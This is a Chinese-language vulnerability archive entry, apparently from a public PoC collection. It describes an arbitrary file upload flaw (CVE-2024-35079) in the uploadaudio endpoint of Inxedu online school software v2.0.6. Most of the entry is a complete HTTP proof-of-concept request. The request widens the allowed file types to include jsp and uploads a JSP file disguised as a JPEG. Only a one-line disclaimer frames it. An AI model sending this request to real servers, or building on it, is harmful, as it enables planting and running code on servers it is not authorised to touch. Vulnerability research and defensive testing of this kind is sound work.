---
title: 因酷教育软件开源网校程序uploadaudio任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 因酷教育软件开源网校程序
published: '2025-09-04'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10149.html
biupoc_url: https://poc.biu.life/ti/y7HkJxQCSZbI-Pu1fZZIPQ9VSD1UjOVB6Fte6S-M2HthLkVCZfnywhvnUGFz3DpwRHImGU9ci26kK7-t84L0p9DsrOjXAvyPAAJ2j3X02WXUElwnrIuOIlCZmg2J24dxudM
references:
- https://www.ddpoc.com/DVB-2025-10149.html
- https://www.cvedetails.com/cve/CVE-2024-35079/
- https://cve.imfht.com/detail/CVE-2024-35079
- https://github.com/AboSteam/POPC/blob/main/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6%E5%BC%80%E6%BA%90%E7%BD%91%E6%A0%A1%E7%A8%8B%E5%BA%8Fgok4%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://shu1l.github.io/2021/02/16/ssm-kuang-jia-shen-ji-xue-xi-yin-ku-wang-xiao-zai-xian-jiao-yu-xi-tong-shen-ji/
- https://www.ddpoc.com/DVB-2024-7723.html
---

# 因酷教育软件开源网校程序uploadaudio任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y7HkJxQCSZbI-Pu1fZZIPQ9VSD1UjOVB6Fte6S-M2HthLkVCZfnywhvnUGFz3DpwRHImGU9ci26kK7-t84L0p9DsrOjXAvyPAAJ2j3X02WXUElwnrIuOIlCZmg2J24dxudM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：因酷教育软件开源网校程序
- **收录日期**：2025-09-04
- **PoC 状态**：Public

## 描述

因酷教育软件开源网校程序 inxedu v2.0.6组件uploadaudio存在任意文件上传漏洞，攻击者可以利用该漏洞在服务器上执行恶意代码控制整个服务器。

## PoC

```http
POST /video/uploadaudio?param=image&fileType=jpg,gif,png,jsp,jpeg HTTP/1.1

Host: {{Hostname}}

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Connection: keep-alive

Content-Length: 415

Content-Type: multipart/form-data; boundary=---------------------------308436435515370414691526924874

Priority: u=4

Upgrade-Insecure-Requests: 1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0



-----------------------------308436435515370414691526924874

Content-Disposition: form-data; name="imgFile"; filename="1.jsp"

Content-Type: image/jpeg



<?xml version="1.0" encoding="UTF-8"?>

<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.1">

    <jsp:directive.page contentType="text/html; charset=UTF-8"/>

    hello

</jsp:root>

-----------------------------308436435515370414691526924874--
```

独立文件：[`pocs/2025/2025_因酷教育软件开源网校程序uploadaudio任意文件上传漏洞.http`](../../pocs/2025/2025_因酷教育软件开源网校程序uploadaudio任意文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10149.html
- https://www.cvedetails.com/cve/CVE-2024-35079/
- https://cve.imfht.com/detail/CVE-2024-35079
- https://github.com/AboSteam/POPC/blob/main/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6%E5%BC%80%E6%BA%90%E7%BD%91%E6%A0%A1%E7%A8%8B%E5%BA%8Fgok4%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://shu1l.github.io/2021/02/16/ssm-kuang-jia-shen-ji-xue-xi-yin-ku-wang-xiao-zai-xian-jiao-yu-xi-tong-shen-ji/
- https://www.ddpoc.com/DVB-2024-7723.html
